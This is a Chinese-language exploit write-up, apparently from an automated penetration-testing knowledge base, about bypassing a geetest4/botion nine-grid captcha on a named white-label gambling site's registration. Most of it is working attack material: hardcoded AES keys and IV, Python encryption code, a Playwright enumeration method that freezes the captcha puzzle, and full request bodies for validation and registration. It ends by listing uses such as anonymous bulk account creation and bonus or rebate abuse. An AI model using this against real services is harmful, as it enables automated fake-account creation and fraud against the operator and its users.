# 白标 /hall 大厅会员注册 botion/geetest4 九宫格人机校验枚举绕过

## 0. 适用面与和 kb 1343 的关系

- 目标族：白标博彩 SaaS 大厅（Cocos Creator/Vue3 前端 + `/hall` 网关 + 多租户 `siteCode` + pig4cloud）。
- 本条针对 `register_validate_mode=3`（botion/geetest4 九宫格题型）的租户：注册处唯一门禁就是九宫格，**无短信、无邮箱**。
- 同协议层参考 kb 1343（`/hall/api/member/register` 短信码必填缺失）：AES-128-CBC、`key=md5(T+md5(T))[2:18]`、`IV=5421698523412578`、`x-data-mode` 头，两套报文可直接复用。
- 两者不互斥：
  - 1343 = 租户 `register_validate_mode=1`（无图形码）时，`verificationCode` **不传就不校验**；
  - 本条 = 租户 `register_validate_mode=3`（强制九宫格）时，**九宫格本身可被受控枚举通过**。
  - 同一站点不同租户可能落在不同档，先读 getSysInfo 再选打法。

## 1. 前置条件

1. 能访问前端站点（本例 `https://8cc131.com`，bundle 里可拿到 `sitecode`、公开静态 `token`、`captcha_id`、`platformId`、前端签名的 AES key）。
2. 租户画像确认：`GET /hall/api/gohal/getSysInfo?currency=USDT&language=zh&platformType=5&osType=0`（头 `siteCode: 2288`）。
   - `register_validate_mode=3` → 走本条九宫格枚举；
   - 注册接口 `POST /hall/api/member/register`，配套校验接口 `POST /hall/api/member/geetest/validate/v4`。
3. 环境：Playwright + Chromium（跑枚举器），python3 + requests + pycryptodome（打 API）。
4. 无需任何已有账号/Cookie。`token` 是前端写死的静态 token（UUID 形态，非用户会话），脱敏后记作 `<STATIC_TOKEN>`。
5. 直连目标，不要经系统代理落到别的出口/网关。

## 2. 协议层（所有 /hall 请求通用，先跑通再谈绕过）

```
Headers（每个请求都要）：
  sitecode: 2288
  x-data-mode: json_cipher
  x-version: 1.1.74
  x-request-id: <随机 uuid>
  device: <设备 uuid>
  token: <STATIC_TOKEN>
  sign: AES-CBC(x-timestamp + nonce, key="tgJt2ol!^E)E8(%P")   # 前端 bundle 硬编码
  Content-Type: application/json
```

请求体加密（AES-128-CBC + **ZeroPad**，不是 PKCS7）：

```python
import hashlib, base64, json
from Crypto.Cipher import AES

IV = b"5421698523412578"

def k(t):
    h = hashlib.md5(t.encode()).hexdigest()
    return hashlib.md5((t + h).encode()).hexdigest()[2:18].encode()

def enc(obj, t, wrap=True):
    pt = json.dumps(obj, separators=(",", ":")).encode()
    pt += b"\x00" * ((16 - len(pt) % 16) % 16)          # ZeroPad
    b64 = base64.b64encode(AES.new(k(t), AES.MODE_CBC, IV).encrypt(pt)).decode()
    return json.dumps({"encryptString": b64}) if wrap else b64
```

- `validate/v4` 与 `userDeviceList` 实测 body 为 `{"encryptString":"<b64>"}`；
- `register` 实测 body 为**裸 base64 密文**（`wrap=False`）；
- 响应体是密文（可能是裸 base64，也可能是 `{"encryptString":...}`），解密后再判 `code`。
- 先拿 `getSysInfo` 做正对照：能解出 `code=1` 说明 key/IV/补齐方式正确。

## 3. 关键点一：九宫格为什么能枚举

botion/geetest4 九宫格的下发→校验链路：

1. 前端 `GET /botion/api/load` 拿到本题的 `lot_number`、`captcha_id`、题面（"选出图中 3 个 XXX"之类的 3/9 选择）。
2. 用户点 3 格后前端 `POST /botion/api/verify`，服务端按 `lot_number` 记录 `fail_count`（`fc`）。
3. 全部选对时 `verify.data.seccode = {lot_number, captcha_output, pass_token, gen_time}`；这四件套之后拿去平台侧 `validate/v4`。

该实现的两个缺陷：

- **`fail_count` 不累加**：每次失败仍回 `fc=1`，不升级难度、不封禁；
- **`lot_number` 不轮换**：同一 `lot_number` 可无限次尝试同一道题。

于是穷举空间只有 C(9,3)=84，期望约 42 次命中，完全落在"数十次请求"的量级。

## 4. 关键点二：枚举器实现（Playwright/Chromium）

`enum3.js` 的核心不是识别图片，而是**冻结题目**：

```
1) page.route('**/botion/api/load', ...) —— 只放行第一次，缓存完整响应体；
   之后所有命中都 fulfillment(缓存的 body)，保证每组枚举的 lot_number/captcha_id 完全一致。
2) 对 84 组 (i,j,k)（0..8 中取 3）：
     a. 清空 captcha 容器，重新 init botion widget（每组都是全新 widget，避免前端内部状态缓存）；
     b. 按索引顺序点 3 个格子；
     c. 读 /botion/api/verify 的结果：
        res=fail  → continue（记录 {"evt":"try","combo":[...],"res":"fail","fc":1}）
        res=success → 保存 verify.data.seccode 到 success.json，break
3) 建议把结果追加写 enum2.jsonl，命中后立刻停，别多打。
```

实测回显（原文）：

```
enum2.jsonl: 38 行 {"evt":"try","combo":[...],"res":"fail","fc":1}
           → {"combo":[0,2,4],"res":"success"}
success.json: {"lot_number":"...","captcha_output":"...","pass_token":"...","gen_time":"..."}
```

命中位置在第二轮（5 次内），说明服务端既不清零也不换题。

> 注意：如果每组都重新请求 `/botion/api/load`，`lot_number` 会变，必然一直 fail。这是最常见的失败原因。

## 5. 关键点三：validate/v4 换 code=1

```
POST /hall/api/member/geetest/validate/v4?currency=USDT&language=zh&platformType=5&osType=0
Headers: 见 §2（token 用 STATIC_TOKEN，非 seccode）
Body 明文（加密后 wrap=true 发）:
{
  "account": "<设备 uuid>",
  "referer": "https://<前端域名>/home/register",
  "captcha_id": "fb563cdbdef8b3ab730527afa51db3d8",
  "lot_number": "<seccode.lot_number>",
  "captcha_output": "<seccode.captcha_output>",
  "pass_token": "<seccode.pass_token>",
  "gen_time": "<seccode.gen_time>",
  "mode": 0
}
```

解密后判据：`{"code":1,"msg":"返回成功","data":""}`。
—— 平台侧二次校验接受了枚举出来的 seccode，说明九宫格结果没有被服务端做设备指纹/时序绑定。

## 6. 关键点四：注册并拿独立会话

```
POST /hall/api/member/register?currency=USDT&language=zh&platformType=5&osType=0
Headers: §2 的全部头，外加
  captcha: {"captcha_id":"fb563cdbdef8b3ab730527afa51db3d8",
            "lot_number":"...","captcha_output":"...","pass_token":"...","gen_time":"..."}
Body 明文（ZeroPad，裸密文发出）:
{
  "domain": "https://<前端域名>",
  "clientType": 5,
  "loginId": "<全新设备 uuid>",
  "os_type": 4,
  "deviceOsType": 4,
  "deviceModel": "Chrome v130.0.0.0",
  "platformType": "1001",
  "operationId": 0,
  "pkgId": 1,
  "fromClub": 2,
  "token": "<STATIC_TOKEN>",
  "version": 9,
  "currency": "USDT",
  "registerLink": "https://<前端域名>/home/register",
  "platformId": "<前端 platformId>",
  "passwd": "<PASSWORD>",
  "registerType": 0,
  "geeToken": "disabled",
  "time": <秒级时间戳>
}
```

成功判据（实测 200 / 4205B，解密后）：

```json
{"code":1,"data":{
  "userId":893792129,
  "needApprove":false,
  "userInfos":{
    "session_key":"<REDACTED>",
    "jwt_token":"<REDACTED>",
    "user_status":1
  }}}
```

要点：

- **`geeToken` 必须是 `disabled`**。把 `pass_token` 塞进 `geeToken` 会 1126（那条是遗留通道，和九宫格不是一回事）；
- 不传手机号、不传邮箱、无短信验证，直接落成 `user_status=1` 的正常会员；
- `userId` 单调递增、每次注册一个，天然支持批量（实测两次建号 userId=893792129 等）。

## 7. 会话有效性验证（区别于游客态）

```
POST /hall/api/member/user/userDeviceList?currency=USDT&language=zh&platformType=5&osType=0
Headers: token: <session_key>   # 注意这里用 session_key 当 token
Body: {"encryptString": AES({}, key=md5(token+userId)[:16])}

→ {"code":1,"data":[{"Id":"14411518807590567887","Useridx":893792129,"OsType":4,"AppVersion":"1.1.74"}]}

GET /hall/api/agent/promote/reportPc/agentInfo
→ {"code":1,"data":{"userIdx":893792129,"userName":"<platformId>","isAgent":false,"agentId":12345}}
```

对照：匿名静态 token 同接口 `userIdx=897658697`（游客），注册后回自身 `893792129` → 拿到的是**独立真实会员会话**。
附带结论：`agentInfo` 注入 `promoterUserIdx` / `userIdx=502106779` 仍回自身值，**无 IDOR**，别在这上面浪费轮次。

## 8. 阴性对照表（判断根因，不是整体失效）

| 改动 | 回显 | 含义 |
|---|---|---|
| 不带 `captcha` 头 | 94B `{"code":1126,"msg":"fb563cdb..."}` | 门禁在位，回吐 captcha_id |
| `geeToken` 填 `pass_token` | 94B / 1126 | geeToken 是另一条遗留通道，必须 disabled |
| `x-data-mode` 改成 `chipher` 或 `text/plain` | 74B / `code=2006`「参数异常」 | 本族新网关用 `json_cipher`，与 kb 1343 的 `chipher` 不同档 |
| 缺 `x-request-id` | 13B / 403 | 网关前置必填 |
| 枚举时每组重请求 `/botion/api/load` | 一直 fail、题面变化 | lot_number 被刷新，等于重新开题 |
| 注册时 `captcha` 里的字段名/值串错 | 1126 | 四件套必须来自同一次 success |

## 9. 影响面与用法

- **匿名批量建号**：每号独立 `session_key/jwt_token`，无短信/邮箱成本，可作为自有账号池，用于后续越权（IDOR/水平权限）、优惠与返水滥用、资金面业务规则测试。
- 危害定级 medium：拿到的是普通会员态，不是管理面；但"人机校验可枚举 + 无限重试"是通用缺陷，凡是 `register_validate_mode=3` 的租户都适用。
- 复用顺序：先 getSysInfo 判档 → 有图形码才走本条；无图形码且短信码可省则走 kb 1343；两条都打不通再退回 recon。

## 10. 落盘产物（原始证据）

```
/opt/artex/data/tasks/36/i4846/
  enum2.jsonl        # 枚举过程逐条记录（combo/res/fc）
  success.json       # 命中的 seccode 四件套
  val6_result.json   # validate/v4 解密结果
  session2.json      # register 返回的 userId/session_key/jwt_token
  lib.py             # AES 加解密 + 头构造
  val6.py            # 换码/注册/会话验证链路
```